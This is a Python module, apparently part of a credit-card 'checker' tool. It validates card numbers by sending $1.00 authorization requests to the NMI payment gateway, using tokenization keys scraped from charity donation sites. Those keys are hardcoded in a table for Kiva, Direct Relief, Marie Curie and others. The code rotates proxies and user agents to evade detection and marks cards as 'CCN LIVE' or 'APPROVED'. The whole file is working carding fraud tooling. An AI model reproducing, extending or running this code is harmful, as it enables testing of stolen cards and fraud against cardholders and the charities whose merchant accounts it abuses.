"""
NMI (Network Merchants Inc) Payment Gateway - Auth Check
Uses NMI's Collect.js for card tokenization

API Flow:
1. Find merchant using NMI/Collect.js
2. Extract tokenization key
3. Create payment token
4. Submit for verification
"""

import requests
import re
import json
import random
from typing import Tuple, Optional, Dict
from faker import Faker
from user_agent import generate_user_agent
import warnings
warnings.filterwarnings('ignore')

# NMI endpoints
NMI_GATEWAY_URL = "https://secure.networkmerchants.com/api/transact.php"
NMI_COLLECT_JS = "https://secure.networkmerchants.com/token/Collect.js"

# Merchants using NMI
MERCHANT_SITES = [
    "https://www.bellalliance.ca/payments/general/",
    "https://plan.ca/donate/",
    "https://app-hsfdonation.heartandstroke.ca/",
    "https://www.kiva.org/donate/supportus",
    "https://donate.directrelief.org/",
    "https://www.mariecurie.org.uk/donate",
]

# Direct NMI tokenization keys (scraped from merchant sites)
NMI_TOKENS = {
    "bellalliance.ca": "Gz7JfuRolKNM4Aff6zaGuT7X0mf3wtoZ",
    "plan.ca": "b82ab40b3935c46b92587ae14ffaad45",
    "heartandstroke.ca": "0982345fd56c40ee831c58fd893295ae",
    "kiva.org": "18f1088ef3e8892a74f943ddaee05e3b",
    "directrelief.org": "43b494c615da1ca45dd002f2f58231b1",
    "mariecurie.org.uk": "ESWMarieCureEnhacedWeb1759232953",
}


def _find_nmi_credentials(html: str) -> Dict:
    """
    Extract NMI configuration from page
    """
    config = {}
    
    # Tokenization Key (from Collect.js config)
    patterns = [
        r'tokenization-key["\s:=\']+["\']?([A-Za-z0-9-]+)',
        r'data-tokenization-key="([^"]+)"',
        r'CollectJS\.configure\(\s*\{[^}]*tokenization-key["\s:\']+["\'"]([^"\']+)',
    ]
    
    for pattern in patterns:
        match = re.search(pattern, html, re.I)
        if match:
            config['tokenizationKey'] = match.group(1)
            break
    
    # Check for Collect.js presence
    if 'collect.js' in html.lower() or 'networkmerchants' in html.lower():
        config['hasNMI'] = True
    
    return config


def _tokenize_card_nmi(session: requests.Session, token_key: str,
                       card_num: str, card_mon: str, card_yer: str,
                       card_cvc: str) -> Tuple[Optional[str], Optional[str]]:
    """
    Tokenize card via NMI Collect.js API
    Returns (token, error)
    """
    
    year = card_yer if len(card_yer) == 4 else f'20{card_yer}'
    
    # NMI direct API (requires API key, not tokenization key)
    # For tokenization, we use a different approach
    
    headers = {
        'Content-Type': 'application/x-www-form-urlencoded',
    }
    
    # This is the direct gateway format
    payload = {
        'security_key': token_key,
        'type': 'auth',
        'ccnumber': card_num,
        'ccexp': f'{card_mon}{year[-2:]}',
        'cvv': card_cvc,
        'amount': '1.00',
        'orderid': f'ORDER_{random.randint(100000, 999999)}',
    }
    
    try:
        r = session.post(NMI_GATEWAY_URL, data=payload, headers=headers, timeout=20)
        
        response = r.text
        
        # Parse response (format: response=1&responsetext=SUCCESS&authcode=...)
        params = dict(x.split('=') for x in response.split('&') if '=' in x)
        
        response_code = params.get('response', '')
        response_text = params.get('responsetext', '')
        
        if response_code == '1':  # Approved
            return params.get('transactionid', 'APPROVED'), None
        elif response_code == '2':  # Declined
            if 'CVV' in response_text.upper() or 'CVV2' in response_text.upper():
                return None, "CVV_MISMATCH"
            if 'EXPIRED' in response_text.upper():
                return None, "EXPIRED"
            if 'INVALID' in response_text.upper():
                return None, "INVALID_CARD"
            if 'INSUFFICIENT' in response_text.upper() or 'NSF' in response_text.upper():
                return None, "INSUFFICIENT_FUNDS"
            if 'DO NOT HONOR' in response_text.upper():
                return None, "DO_NOT_HONOR"
                
            return None, f"DECLINED: {response_text[:30]}"
        elif response_code == '3':  # Error
            return None, f"ERROR: {response_text[:30]}"
        else:
            return None, f"Unknown response: {response_code}"
            
    except Exception as e:
        return None, str(e)[:40]


def nmi_auth_check(card_num: str, card_mon: str, card_yer: str, 
                   card_cvc: str, proxy=None) -> Tuple[str, bool]:
    """
    Check card via NMI payment gateway
    
    Returns: (status_message, success)
    """
    from gates.utilities import parse_proxy
    
    session = requests.Session()
    if proxy:
        proxies = parse_proxy(proxy)
        if proxies:
            session.proxies = proxies
    
    ua = generate_user_agent()
    
    headers = {
        'User-Agent': ua,
        'Accept': 'text/html,application/xhtml+xml,application/xml;q=0.9,*/*;q=0.8',
    }
    
    # Try each pre-scraped token directly
    for merchant, token_key in NMI_TOKENS.items():
        try:
            result, error = _tokenize_card_nmi(
                session, token_key,
                card_num, card_mon, card_yer, card_cvc
            )
            
            if error:
                if error == "CVV_MISMATCH":
                    return ("CCN LIVE ✅ CVV Mismatch (NMI)", True)
                elif error == "EXPIRED":
                    return ("DECLINED ❌ Expired Card", True)
                elif error == "INVALID_CARD":
                    return ("DECLINED ❌ Invalid Card", True)
                elif error == "INSUFFICIENT_FUNDS":
                    return ("CCN LIVE ✅ Insufficient Funds (NMI)", True)
                elif error == "DO_NOT_HONOR":
                    return ("DECLINED ❌ Do Not Honor", True)
                else:
                    return (f"DECLINED ❌ {error}", True)
            
            if result:
                return (f"APPROVED ✅ Auth: {result[:10]}... (NMI)", True)
                
        except Exception as e:
            continue
    
    return ("DECLINED ❌ No NMI merchant accessible", False)


def health_check() -> bool:
    """Quick health check"""
    try:
        r = requests.get("https://secure.networkmerchants.com", timeout=5)
        return r.status_code < 500
    except:
        return False
